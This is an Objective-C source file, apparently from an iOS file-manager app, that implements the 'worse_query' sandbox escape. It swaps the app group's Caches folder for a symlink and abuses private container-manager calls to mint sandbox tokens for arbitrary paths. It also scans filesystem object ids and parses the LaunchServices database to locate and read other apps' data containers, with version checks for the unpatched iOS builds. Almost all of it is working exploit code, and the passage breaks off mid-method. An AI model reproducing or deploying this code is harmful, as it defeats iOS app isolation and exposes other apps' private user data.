//
//  SandboxEscape.m — GT Files
//
//  worse_query by Taj C (forcequit), https://github.com/forcequitOS/worse_query
//  Adapted from WQ Files (kolbicz/WQFiles) under GPL-3.0-or-later.
//

#import "SandboxEscape.h"
#import "Hotdog.h"
#import <dlfcn.h>
#import <dirent.h>
#import <errno.h>
#import <fcntl.h>
#import <stdatomic.h>
#import <string.h>
#import <sys/mount.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <sys/xattr.h>
#import <unistd.h>
#import <xpc/xpc.h>

#pragma mark - Log

static NSMutableString *gLog;
static NSLock *gLogLock;
static const NSUInteger kGTLogMax = 96 * 1024;

static void GTLog(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    NSLog(@"[gtgo] %@", line);
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gLog = [NSMutableString new];
        gLogLock = [NSLock new];
    });
    [gLogLock lock];
    [gLog appendFormat:@"%@\n", line];
    if (gLog.length > kGTLogMax + kGTLogMax / 4) {
        NSRange cut = [gLog rangeOfString:@"\n" options:0
                                    range:NSMakeRange(gLog.length - kGTLogMax, kGTLogMax)];
        NSUInteger end = cut.location == NSNotFound ? gLog.length - kGTLogMax : NSMaxRange(cut);
        [gLog deleteCharactersInRange:NSMakeRange(0, end)];
    }
    [gLogLock unlock];
}

#pragma mark - Helpers

static NSString *GTErrno(int err) {
    return [NSString stringWithFormat:@"%s (errno %d)", strerror(err), err];
}

static BOOL GTIsDir(NSString *path) {
    struct stat st;
    return path.length && lstat(path.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

static int GTOpenDirNoLinks(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return -1;
    struct stat st;
    if (lstat(p, &st) != 0 || !S_ISDIR(st.st_mode)) return -1;
    return open(p, O_RDONLY | O_DIRECTORY | O_CLOEXEC);
}

static NSString *GTNormalizePath(NSString *path) {
    if (!path.length) return nil;
    NSString *p = path.stringByStandardizingPath;
    if ([p hasPrefix:@"/var/"]) p = [@"/private" stringByAppendingString:p];
    return p;
}

#pragma mark - App Group

typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task, CFStringRef entitlement, CFErrorRef *error);

static NSString *GTAppGroupIdentifier(void) {
    SecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) return nil;
    CFTypeRef value = SecTaskCopyValueForEntitlement(task, CFSTR("com.apple.security.application-groups"), NULL);
    CFRelease(task);
    if (!value) return nil;
    NSArray *groups = (__bridge_transfer NSArray *)value;
    NSString *fallback = nil;
    for (id g in groups) {
        if (![g isKindOfClass:NSString.class]) continue;
        if (!fallback) fallback = g;
        // Signing tools may drop unregistered groups; prefer one whose
        // container actually exists so file access survives re-signing.
        NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:g];
        if (url && [NSFileManager.defaultManager fileExistsAtPath:url.path]) return g;
    }
    return fallback;
}

static NSString *GTAppGroupPath(void) {
    NSString *group = GTAppGroupIdentifier();
    if (!group) return nil;
    NSURL *url = [NSFileManager.defaultManager containerURLForSecurityApplicationGroupIdentifier:group];
    return url.path;
}

#pragma mark - worse_query

// ── container manager API ──────────────────────────────────────────────

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_u64_fn)(void *, uint64_t);
typedef void (*cq_set_ids_fn)(void *, xpc_object_t);
typedef void *(*cq_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_token_fn)(void *);
typedef const char *(*co_get_path_fn)(void *);
typedef int64_t (*ext_consume_fn)(const char *);
typedef int (*ext_release_fn)(int64_t);

static void *gCMgr;
static cq_create_fn  _cq_create;
static cq_set_u64_fn _cq_setClass, _cq_setFlags, _cq_setPart;
static cq_set_ids_fn _cq_setGroups;
static cq_result_fn  _cq_singleResult;
static cq_free_fn    _cq_free;
static cq_token_fn   _cq_copyToken;
static ext_consume_fn _extConsume;
static ext_release_fn _extRelease;
static co_get_path_fn _co_getPath;

static BOOL GTInitContainerMgr(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gCMgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
        if (!gCMgr) return;
        _cq_create       = (cq_create_fn)dlsym(gCMgr, "container_query_create");
        _cq_setClass     = (cq_set_u64_fn)dlsym(gCMgr, "container_query_set_class");
        _cq_setGroups    = (cq_set_ids_fn)dlsym(gCMgr, "container_query_set_group_identifiers");
        _cq_setFlags     = (cq_set_u64_fn)dlsym(gCMgr, "container_query_operation_set_flags");
        _cq_setPart      = (cq_set_u64_fn)dlsym(gCMgr, "container_query_operation_set_part");
        _cq_singleResult = (cq_result_fn)dlsym(gCMgr, "container_query_get_single_result");
        _cq_free         = (cq_free_fn)dlsym(gCMgr, "container_query_free");
        _cq_copyToken    = (cq_token_fn)dlsym(gCMgr, "container_copy_sandbox_token");
        _co_getPath      = (co_get_path_fn)dlsym(gCMgr, "container_object_get_path");
        _extConsume      = (ext_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
        _extRelease      = (ext_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    });
    return gCMgr && _cq_create && _cq_setClass && _cq_setGroups && _cq_setFlags
        && _cq_setPart && _cq_singleResult && _cq_free && _cq_copyToken && _extConsume;
}

// ── cache swap ─────────────────────────────────────────────────────────
//
// The swap must be recoverable after a crash: a marker recording the target
// and the original Caches inode is written durably first. Recovery removes
// only the exact symlink named in the marker and restores the preserved
// folder; anything else fails closed and is left untouched.

static NSString *const kMarker     = @".gt-caches-swap.plist";
static NSString *const kMarkerTemp = @".gt-caches-swap.plist.tmp";
static NSString *const kSaved      = @".gt-caches-preserved";

static BOOL GTWriteAll(int fd, NSData *data) {
    const uint8_t *bytes = data.bytes;
    size_t done = 0;
    while (done < data.length) {
        ssize_t n = write(fd, bytes + done, data.length - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) return NO;
        done += (size_t)n;
    }
    return YES;
}

static NSDictionary *GTReadMarker(int libraryFD) {
    int fd = openat(libraryFD, kMarker.UTF8String, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return nil;
    struct stat st;
    NSDictionary *record = nil;
    if (fstat(fd, &st) == 0 && st.st_size > 0 && st.st_size <= 65536) {
        NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)st.st_size];
        size_t done = 0;
        BOOL ok = YES;
        while (done < data.length) {
            ssize_t n = read(fd, (uint8_t *)data.mutableBytes + done, data.length - done);
            if (n < 0 && errno == EINTR) continue;
            if (n <= 0) { ok = NO; break; }
            done += (size_t)n;
        }
        if (ok) {
            id plist = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
            if ([plist isKindOfClass:NSDictionary.class]) record = plist;
        }
    }
    close(fd);
    return record;
}

// Undo a swap (or a crashed half-swap). Only the symlink whose target the
// marker names is removed; a foreign Caches entry makes recovery fail.
static BOOL GTRecoverCacheSwap(int libraryFD) {
    NSDictionary *record = GTReadMarker(libraryFD);
    NSString *target = [record[@"Target"] isKindOfClass:NSString.class] ? record[@"Target"] : nil;

    struct stat cst;
    if (fstatat(libraryFD, "Caches", &cst, AT_SYMLINK_NOFOLLOW) == 0) {
        if (S_ISLNK(cst.st_mode)) {
            if (!record) return NO;   // a link not ours: never touch it unasked
            char link[1024];
            ssize_t n = readlinkat(libraryFD, "Caches", link, sizeof(link) - 1);
            link[n > 0 ? n : 0] = 0;
            BOOL ours = target.length && strcmp(link, target.fileSystemRepresentation) == 0;
            if (!ours) {
                GTLog(@"swap: Caches is a link to %s, not the recorded target; leaving it alone", link);
                return NO;
            }
            if (unlinkat(libraryFD, "Caches", 0) != 0) return NO;
        } else if (!record && fstatat(libraryFD, kSaved.UTF8String, &cst, AT_SYMLINK_NOFOLLOW) == 0) {
            return NO;   // preserved folder without a marker: unclear state
        }
    } else if (errno != ENOENT) {
        return NO;
    }

    struct stat sst;
    if (fstatat(libraryFD, kSaved.UTF8String, &sst, AT_SYMLINK_NOFOLLOW) == 0) {
        if (renameat(libraryFD, kSaved.UTF8String, libraryFD, "Caches") != 0) return NO;
    } else if (errno == ENOENT) {
        // A fresh group container may never have had a Caches folder.
        if (fstatat(libraryFD, "Caches", &cst, AT_SYMLINK_NOFOLLOW) != 0) {
            if (errno != ENOENT || mkdirat(libraryFD, "Caches", 0755) != 0) return NO;
        }
    } else {
        return NO;
    }

    if (unlinkat(libraryFD, kMarker.UTF8String, 0) != 0 && errno != ENOENT) return NO;
    return YES;
}

// Swap: durable marker first, then Caches -> preserved, then the symlink.
static BOOL GTSwapCache(int libraryFD, NSString *target) {
    if (!GTRecoverCacheSwap(libraryFD)) {
        GTLog(@"swap: leftover state can't be recovered; refusing to swap");
        return NO;
    }
    struct stat st;
    if (fstatat(libraryFD, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) {
        if (errno != ENOENT || mkdirat(libraryFD, "Caches", 0755) != 0
            || fstatat(libraryFD, "Caches", &st, AT_SYMLINK_NOFOLLOW) != 0) return NO;
    }
    if (!S_ISDIR(st.st_mode)) {
        GTLog(@"swap: Library/Caches is not a folder; refusing to swap");
        return NO;
    }

    NSDictionary *record = @{ @"Device": @(st.st_dev), @"Inode": @(st.st_ino), @"Target": target };
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:record
                                                              format:NSPropertyListBinaryFormat_v1_0
                                                             options:0 error:nil];
    if (!data) return NO;
    unlinkat(libraryFD, kMarkerTemp.UTF8String, 0);
    int mfd = openat(libraryFD, kMarkerTemp.UTF8String, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (mfd < 0) return NO;
    BOOL ok = GTWriteAll(mfd, data);
    if (close(mfd) != 0) ok = NO;
    if (!ok) {
        unlinkat(libraryFD, kMarkerTemp.UTF8String, 0);
        return NO;
    }
    if (renameat(libraryFD, kMarkerTemp.UTF8String, libraryFD, kMarker.UTF8String) != 0) {
        unlinkat(libraryFD, kMarkerTemp.UTF8String, 0);
        return NO;
    }
    if (renameat(libraryFD, "Caches", libraryFD, kSaved.UTF8String) != 0) return NO;
    if (symlinkat(target.fileSystemRepresentation, libraryFD, "Caches") != 0) {
        renameat(libraryFD, kSaved.UTF8String, libraryFD, "Caches");
        unlinkat(libraryFD, kMarker.UTF8String, 0);
        return NO;
    }
    return YES;
}

// ── token management ───────────────────────────────────────────────────

static NSMutableDictionary<NSString *, NSNumber *> *gTokenCache;
static NSMutableArray<NSString *> *gTokenOrder;
static NSLock *gTokenLock;
static const NSUInteger kMaxTokens = 192;

static void GTInitTokenCache(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gTokenCache = [NSMutableDictionary new];
        gTokenOrder = [NSMutableArray new];
        gTokenLock  = [NSLock new];
    });
}

static int64_t GTQueryToken(NSString *group, BOOL altFlags, NSString *target) {
    if (!GTInitContainerMgr()) return -2;

    NSString *groupPath = GTAppGroupPath();
    if (!groupPath) return -1;
    NSString *libraryPath = [groupPath stringByAppendingPathComponent:@"Library"];
    [NSFileManager.defaultManager createDirectoryAtPath:libraryPath withIntermediateDirectories:YES attributes:nil error:nil];

    int libraryFD = GTOpenDirNoLinks(libraryPath);
    if (libraryFD < 0) return -4;

    if (!GTSwapCache(libraryFD, target)) {
        close(libraryFD);
        return -4;
    }

    void *query = _cq_create();
    if (!query) {
        GTRecoverCacheSwap(libraryFD);
        close(libraryFD);
        return -3;
    }

    char *token = NULL;
    @try {
        _cq_setClass(query, 7);  // app group container
        xpc_object_t ident = xpc_string_create(group.UTF8String);
        _cq_setGroups(query, ident);
        _cq_setPart(query, 3);   // Library/Caches
        _cq_setFlags(query, altFlags ? 0x0000000800000000ULL : 0x0000008000000000ULL);
        void *result = _cq_singleResult(query);
        if (result && _co_getPath) {
            static dispatch_once_t logged;
            dispatch_once(&logged, ^{
                const char *p = _co_getPath(result);
                GTLog(@"grant: token query answers for %s", p && p[0] ? p : "(no path)");
            });
        }
        token = result ? _cq_copyToken(result) : NULL;
        if (token) {
            static int described;
            if (described < 2) {
                described++;
                NSString *text = @(token) ?: @"";
                NSRange cut = [text rangeOfString:@";"];
                if (cut.location != NSNotFound && text.length - NSMaxRange(cut) < 400) {
                    GTLog(@"grant: token (%@ flags) covers: %@", altFlags ? @"other" : @"standard",
                          [text substringFromIndex:NSMaxRange(cut)]);
                }
            }
        }
    } @finally {
        _cq_free(query);
    }

    int recoverErr = 0;
    if (!GTRecoverCacheSwap(libraryFD)) recoverErr = errno ?: EIO;
    close(libraryFD);

    if (!token) return -5;
    int64_t handle = _extConsume(token);
    free(token);
    if (handle < 0) return -7;
    if (recoverErr) {
        if (_extRelease) _extRelease(handle);
        return -8;
    }
    return handle;
}

static BOOL GTWorseQueryPathOpenable(NSString *path) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    // EACCES is ordinary file permissions; only a sandbox denial means the
    // token did not help.
    return errno != EPERM;
}

static BOOL GTWorseQueryGrant(NSString *path) {
    GTInitTokenCache();

    NSString *key = GTNormalizePath(path);
    if (!key.length) return NO;

    [gTokenLock lock];
    NSNumber *known = gTokenCache[key];
    if (known) {
        [gTokenOrder removeObject:key];
        [gTokenOrder addObject:key];
        [gTokenLock unlock];
        return YES;
    }

    while (gTokenOrder.count >= kMaxTokens) {
        NSString *oldest = gTokenOrder.firstObject;
        int64_t h = gTokenCache[oldest].longLongValue;
        if (_extRelease && h >= 0) _extRelease(h);
        [gTokenCache removeObjectForKey:oldest];
        [gTokenOrder removeObjectAtIndex:0];
    }

    NSString *group = GTAppGroupIdentifier();
    if (!group) { [gTokenLock unlock]; return NO; }

    int64_t handle = GTQueryToken(group, NO, key);
    if (handle >= 0 && !GTWorseQueryPathOpenable(key)) {
        if (_extRelease) _extRelease(handle);
        handle = GTQueryToken(group, YES, key);
        if (handle >= 0 && !GTWorseQueryPathOpenable(key)) {
            if (_extRelease) _extRelease(handle);
            handle = -9;
        }
    }

    if (handle >= 0) {
        gTokenCache[key] = @(handle);
        [gTokenOrder addObject:key];
    } else if (handle == -4 || handle == -8) {
        GTLog(@"grant: token query for %@ failed (%lld); the App Group access cache needs attention", key, (long long)handle);
    }
    [gTokenLock unlock];
    return handle >= 0;
}

#pragma mark - iOS version checks

// Patched in 27.3 beta 2 (24C5049d) and later (same rule as WQ Files).
static BOOL GTWorseQuerySupportedOS(void) {
    if (NSProcessInfo.processInfo.operatingSystemVersion.majorVersion < 26) return NO;
    char build[32] = {0};
    size_t len = sizeof(build) - 1;
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) return YES;
    const char *s = build;
    int major = 0, number = 0, digits = 0;
    while (*s >= '0' && *s <= '9') { major = major * 10 + (*s++ - '0'); digits++; }
    if (!digits || *s < 'A' || *s > 'Z') return YES;
    char train = *s++;
    digits = 0;
    while (*s >= '0' && *s <= '9' && digits < 6) { number = number * 10 + (*s++ - '0'); digits++; }
    if (!digits) return YES;
    if (major != 24) return major < 24;
    if (train != 'C') return train < 'C';
    return !(number >= 5000 && number < 5049);
}

#pragma mark - Container identification

// iOS 27.2 replaced the container's identifier attribute with
// "com.apple.containermanager.identity": text lines such as
// "v: 01", "schema: 002", "uuid: …", "identifier: com.weaver.emobile10".
static NSString *GTIdentifierFromIdentityAttribute(NSData *value) {
    if (value.length == 0 || value.length > 4096) return nil;
    NSString *text = [[NSString alloc] initWithData:value encoding:NSUTF8StringEncoding];
    if (!text) return nil;
    NSString *found = nil;
    for (NSString *raw in [text componentsSeparatedByString:@"\n"]) {
        NSString *line = [raw stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (![line hasPrefix:@"identifier:"]) continue;
        NSString *ident = [[line substringFromIndex:11] stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceCharacterSet];
        if (!ident.length || [ident rangeOfCharacterFromSet:NSCharacterSet.whitespaceAndNewlineCharacterSet].location != NSNotFound) return nil;
        if (found) return nil;
        found = ident;
    }
    return found;
}

static NSString *GTXattrString(NSString *path, const char *name) {
    char buf[4096];
    ssize_t n = getxattr(path.fileSystemRepresentation, name, buf, sizeof(buf) - 1, 0, 0);
    if (n <= 0) return nil;
    return [[NSString alloc] initWithBytes:buf length:(NSUInteger)n encoding:NSUTF8StringEncoding];
}

// The bundle/group identifier of a container. The xattr attributes need no
// file permission but do need the container's sandbox token; the metadata
// plist is root-only on current systems and only used as a last resort.
static NSString *GTReadContainerIdentifier(NSString *path) {
    NSString *ident = GTXattrString(path, "com.apple.containermanager.identifier");
    if (ident.length) return ident;

    if (!GTWorseQueryGrant(path)) return nil;

    ident = GTXattrString(path, "com.apple.containermanager.identifier");
    if (ident.length) return ident;

    char buf[4096];
    ssize_t n = getxattr(path.fileSystemRepresentation, "com.apple.containermanager.identity",
                         buf, sizeof(buf) - 1, 0, 0);
    if (n > 0) {
        ident = GTIdentifierFromIdentityAttribute([NSData dataWithBytes:buf length:(NSUInteger)n]);
        if (ident.length) return ident;
    }

    NSString *meta = [path stringByAppendingPathComponent:@".com.apple.mobile_container_manager.metadata.plist"];
    NSData *data = [NSData dataWithContentsOfFile:meta];
    if (data.length && data.length < 256 * 1024) {
        id plist = [NSPropertyListSerialization propertyListWithData:data options:0 format:NULL error:nil];
        id value = [plist isKindOfClass:NSDictionary.class] ? plist[@"MCMMetadataIdentifier"] : nil;
        if ([value isKindOfClass:NSString.class] && [value length]) return value;
    }
    return nil;
}

#pragma mark - Container lookup

static NSString *const kContainerParent = @"/private/var/mobile/Containers/Data/Application";
static NSString *const kContainerCacheKey = @"GTContainerPath";

// fsgetpath: resolve a filesystem object id to a path. Not in the public SDK.
extern ssize_t fsgetpath(char *buf, size_t buflen, fsid_t *fsid, uint64_t objid);

static const int64_t kGTInodeMargin = 100000;

static int64_t GTProbeVolumeMaxInode(fsid_t *outFsid) {
    NSString *dir = NSSearchPathForDirectoriesInDomains(NSCachesDirectory, NSUserDomainMask, YES).firstObject;
    if (!dir.length) return -1;
    NSString *probe = [dir stringByAppendingPathComponent:
                       [NSString stringWithFormat:@"gt-probe-%u", arc4random()]];
    int fd = open(probe.fileSystemRepresentation, O_CREAT | O_EXCL | O_WRONLY | O_CLOEXEC, 0600);
    if (fd < 0) return -1;
    struct stat st = {0};
    struct statfs sfs = {0};
    BOOL ok = fstat(fd, &st) == 0 && fstatfs(fd, &sfs) == 0;
    close(fd);
    unlink(probe.fileSystemRepresentation);
    if (!ok) return -1;
    if ((uint64_t)st.st_ino > (uint64_t)INT64_MAX - (uint64_t)kGTInodeMargin) return -1;
    *outFsid = sfs.f_fsid;
    return (int64_t)st.st_ino + kGTInodeMargin;
}

// Scan object ids newest-first for direct children of Data/Application and
// identify each one, stopping at the first match. APFS hands out ids in
// increasing order, so recently installed apps are found quickly.
static NSString *GTScanForContainer(NSString *bundleID,
                                    void (^progress)(int64_t done, int64_t total)) {
    fsid_t fsid;
    int64_t maxInode = GTProbeVolumeMaxInode(&fsid);
    if (maxInode <= 0) {
        GTLog(@"scan: volume probe failed");
        return nil;
    }
    GTLog(@"scan: object ids up to %lld; scanning newest first", (long long)maxInode);

    static const char prefix[] = "/private/var/mobile/Containers/Data/Application/";
    const size_t plen = sizeof(prefix) - 1;
    const int64_t chunk = 65536;

    __block _Atomic int64_t nextChunk = maxInode / chunk;
    __block _Atomic bool stop = false;
    __block _Atomic int64_t checkedIds = 0, candidates = 0;
    __block NSString *match = nil;
    NSLock *resultLock = [NSLock new];
    NSLock *logLock = [NSLock new];
    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();

    NSUInteger cores = NSProcessInfo.processInfo.activeProcessorCount;
    size_t workers = MAX((NSUInteger)2, MIN((NSUInteger)4, cores / 2));
    dispatch_apply(workers, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^(size_t w) {
        fsid_t id = fsid;
        char buf[1200];
        for (;;) {
            if (atomic_load(&stop)) return;
            int64_t c = atomic_fetch_sub(&nextChunk, 1);
            if (c < 0) return;
            int64_t first = c * chunk;
            int64_t last = MIN(first + chunk - 1, maxInode);
            for (int64_t ino = first; ino <= last; ino++) {
                if ((ino & 511) == 0 && atomic_load(&stop)) return;
                ssize_t n = fsgetpath(buf, sizeof(buf), &id, (uint64_t)ino);
                if (n <= 0) continue;
                if (strncmp(buf, prefix, plen) != 0) continue;
                const char *rest = buf + plen;
                if (strlen(rest) != 36) continue;   // direct container roots only
                atomic_fetch_add(&candidates, 1);
                NSString *path = @(buf);
                if ([GTReadContainerIdentifier(path) isEqualToString:bundleID]) {
                    [resultLock lock];
                    if (!match) match = path;
                    [resultLock unlock];
                    atomic_store(&stop, true);
                    GTLog(@"scan: found %@ at id %lld", bundleID, (long long)ino);
                    return;
                }
            }
            int64_t done = maxInode - first;
            if (progress && done % (chunk * 8) < chunk) progress(done, maxInode);
            [logLock lock];
            int64_t now = atomic_load(&checkedIds) + (last - first + 1);
            atomic_store(&checkedIds, now);
            [logLock unlock];
        }
    });

    if (!match) {
        GTLog(@"scan: no container for %@ among %lld ids (%lld scanned, %.1f s)", bundleID,
              (long long)atomic_load(&candidates), (long long)atomic_load(&checkedIds),
              CFAbsoluteTimeGetCurrent() - started);
    }
    return match;
}

#pragma mark - LaunchServices store

// lsd keeps the LaunchServices database in its own container and rewrites it
// on every app install or update, so it is among the newest objects on the
// volume. It maps bundle ids straight to data containers: a short newest-first
// object-id scan finds it in seconds, far faster than walking every container.

static NSString *const kStoreCacheKey = @"GTLSStorePath";
static const NSTimeInterval kStoreScanLimit = 20.0;
static const NSUInteger kStoreMaxBytes = 128 * 1024 * 1024;

static NSData *GTReadWholeFile(NSString *path, NSUInteger maxLength) {
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return nil;
    struct stat st;
    NSData *result = nil;
    if (fstat(fd, &st) == 0 && st.st_size > 0 && (NSUInteger)st.st_size <= maxLength) {
        NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)st.st_size];
        uint8_t *bytes = data.mutableBytes;
        size_t done = 0;
        BOOL ok = YES;
        while (done < data.length) {
            ssize_t n = read(fd, bytes + done, data.length - done);
            if (n < 0 && errno == EINTR) continue;
            if (n <= 0) { ok = NO; break; }
            done += (size_t)n;
        }
        if (ok) result = data;
    }
    close(fd);
    return result;
}

static NSData *GTLoadLSStore(NSString *path) {
    NSData *data = GTReadWholeFile(path, kStoreMaxBytes);
    if (data) return data;
    if (!GTWorseQueryGrant(path)) return nil;
    return GTReadWholeFile(path, kStoreMaxBytes);
}

static BOOL GTIsLSStoreName(const char *name) {
    static const char prefix[] = "com.apple.LaunchServices-";
    static const char suffix[] = ".csstore";
    size_t length = strlen(name);
    size_t prefixLength = sizeof(prefix) - 1;
    size_t suffixLength = sizeof(suffix) - 1;
    return length > prefixLength + suffixLength
        && strncmp(name, prefix, prefixLength) == 0
        && strcmp(name + length - suffixLength, suffix) == 0;
}

static NSString *GTFindLSStore(void) {
    fsid_t fsid;
    int64_t maxInode = GTProbeVolumeMaxInode(&fsid);
    if (maxInode <= 0) {
        GTLog(@"store: volume probe failed");
        return nil;
    }

    CFAbsoluteTime started = CFAbsoluteTimeGetCurrent();
    const int64_t chunk = 32768;
    __block _Atomic int64_t nextChunk = 0;
    __block _Atomic bool stop = false;
    __block NSString *found = nil;
    NSLock *resultLock = [NSLock new];

    dispatch_apply(4, dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^(size_t w) {
        fsid_t id = fsid;
        char buf[1200];
        for (;;) {
            if (atomic_load(&stop)) return;
            if (CFAbsoluteTimeGetCurrent() - started > kStoreScanLimit) {
                atomic_store(&stop, true);
                return;
            }
            int64_t c = atomic_fetch_add(&nextChunk, 1);
            int64_t last = maxInode - c * chunk;
            if (last < 1) return;
            int64_t first = MAX((int64_t)1, last - chunk + 1);
            for (int64_t ino = last; ino >= first; ino--) {
                if ((ino & 255) == 0 && atomic_load(&stop)) return;
                if (fsgetpath(buf, sizeof(buf), &id, (uint64_t)ino) <= 0) continue;
                const char *name = strrchr(buf, '/');
                if (!GTIsLSStoreName(name ? name + 1 : buf)) continue;
                [resultLock lock];
                if (!found) found = @(buf);
                [resultLock unlock];
                atomic_store(&stop, true);
                return;
            }
        }
    });

    if (found) {
        GTLog(@"store: found %@ in %.2f s", found, CFAbsoluteTimeGetCurrent() - started);
    } else {
        GTLog(@"store: no LaunchServices database among the newest ids (%.1f s limit)",
              kStoreScanLimit);
    }
    return found;
}

static uint32_t GTRd32(const uint8_t *p) {
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24);
}

static BOOL GTIsAppContainerPath(NSString *path) {
    if (![path isKindOfClass:NSString.class]) return NO;
    if (![path containsString:@"/Containers/Data/Application/"]) return NO;
    NSString *uuid = path.lastPathComponent;
    return uuid.length == 36 && [[[NSUUID alloc] initWithUUIDString:uuid] isKindOfClass:NSUUID.class];
}

// The database keeps every string as [id u32][length u32][utf8 bytes] at a
// 4-byte-aligned slot, and record fields reference a string by its id << 2.
// Rather than pinning down whole record layouts (they shift per iOS release),
// this collects the container-path strings and the bundle-id string id, then
// looks right after each field that carries the bundle-id reference.
static NSString *GTContainerFromLSStore(NSData *data, NSString *bundleID) {
    const uint8_t *base = data.bytes;
    const size_t size = data.length;
    if (size < 0x1000) return nil;

    static const char needle[] = "/var/mobile/Containers/Data/";
    const size_t needleLength = sizeof(needle) - 1;
    NSMutableDictionary<NSNumber *, NSString *> *paths = [NSMutableDictionary dictionary];
    const uint8_t *end = base + size;
    const uint8_t *cursor = base;
    while (cursor < end) {
        const uint8_t *hit = memmem(cursor, (size_t)(end - cursor), needle, needleLength);
        if (!hit) break;
        cursor = hit + needleLength;
        const uint8_t *start = hit;
        if ((size_t)(hit - base) >= 8 && memcmp(hit - 8, "/private", 8) == 0) start = hit - 8;
        size_t offset = (size_t)(start - base);
        if (offset < 8 || (offset & 3)) continue;
        uint32_t length = GTRd32(start - 4);
        uint32_t sid = GTRd32(start - 8);
        if (length < needleLength || length > 1024 || !sid || (sid & 0xC0000000)) continue;
        if (paths[@(sid)]) continue;
        NSString *path = [[NSString alloc] initWithBytes:start length:length encoding:NSUTF8StringEncoding];
        if (path.length) paths[@(sid)] = path;
    }
    if (!paths.count) {
        GTLog(@"store: no container paths in the database");
        return nil;
    }

    NSData *bidData = [bundleID dataUsingEncoding:NSUTF8StringEncoding];
    const uint8_t *bid = bidData.bytes;
    const size_t bidLength = bidData.length;
    NSMutableArray<NSNumber *> *refs = [NSMutableArray array];
    cursor = base;
    while ((size_t)(end - cursor) >= bidLength) {
        const uint8_t *hit = memmem(cursor, (size_t)(end - cursor), bid, bidLength);
        if (!hit) break;
        cursor = hit + bidLength;
        size_t offset = (size_t)(hit - base);
        if (offset < 8 || (offset & 3)) continue;
        if (GTRd32(hit - 4) != bidLength) continue;   // a longer id that merely starts the same
        uint32_t sid = GTRd32(hit - 8);
        if (!sid || (sid & 0xC0000000)) continue;
        NSNumber *ref = @(sid << 2);
        if (![refs containsObject:ref]) [refs addObject:ref];
    }
    if (!refs.count) {
        GTLog(@"store: the database doesn't know %@", bundleID);
        return nil;
    }

    // The container field trails the bundle-id field by 0x54–0x6c across the
    // known iOS 26–27 layouts; a window around the field covers drift.
    static const int knownSteps[] = {0x60, 0x5c, 0x58, 0x54, 0x64, 0x68, 0x50, 0x70, 0x4c, 0x74};
    for (NSNumber *ref in refs) {
        uint32_t value = ref.unsignedIntValue;
        for (size_t q = 0; q + 4 <= size; q += 4) {
            if (GTRd32(base + q) != value) continue;
            for (size_t i = 0; i < sizeof(knownSteps) / sizeof(knownSteps[0]); i++) {
                size_t at = q + (size_t)knownSteps[i];
                if (at + 4 > size) continue;
                NSString *path = paths[@(GTRd32(base + at) >> 2)];
                if (GTIsAppContainerPath(path)) return path;
            }
            for (int step = 4; step <= 0x120; step += 4) {
                size_t ahead = q + (size_t)step;
                if (ahead + 4 <= size) {
                    NSString *path = paths[@(GTRd32(base + ahead) >> 2)];
                    if (GTIsAppContainerPath(path)) return path;
                }
                if (q >= (size_t)step) {
                    NSString *path = paths[@(GTRd32(base + q - (size_t)step) >> 2)];
                    if (GTIsAppContainerPath(path)) return path;
                }
            }
        }
    }
    GTLog(@"store: %@ has no readable container record", bundleID);
    return nil;
}

#pragma mark - SandboxEscape

@interface SandboxEscape ()
@property (atomic, copy, nullable) NSString *progressText;
@end

@implementation SandboxEscape {
    NSString *_group;
}

+ (instancetype)shared {
    static SandboxEscape *instance;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ instance = [SandboxEscape new]; });
    return instance;
}

- (instancetype)init {
    if (self = [super init]) {
        _group = GTAppGroupIdentifier();
    }
    return self;
}

- (BOOL)available {
    if (GTAppGroupIdentifier() != nil && GTWorseQuerySupportedOS()) return YES;
    return wq_hotdog_has_carrier();
}

- (NSString *)statusDescription {
    BOOL worse = GTAppGroupIdentifier() != nil && GTWorseQuerySupportedOS();
    if (worse) return @"沙箱逃逸已就绪 · worse_query";
    char build[32] = {0};
    size_t len = sizeof(build) - 1;
    sysctlbyname("kern.osversion", build, &len, NULL, 0);
    NSString *patchNote = GTWorseQuerySupportedOS() ? @"缺少 App Group 授权" :
        [NSString stringWithFormat:@"当前系统（%s）已不支持 worse_query", build];
    if (wq_hotdog_has_carrier()) {
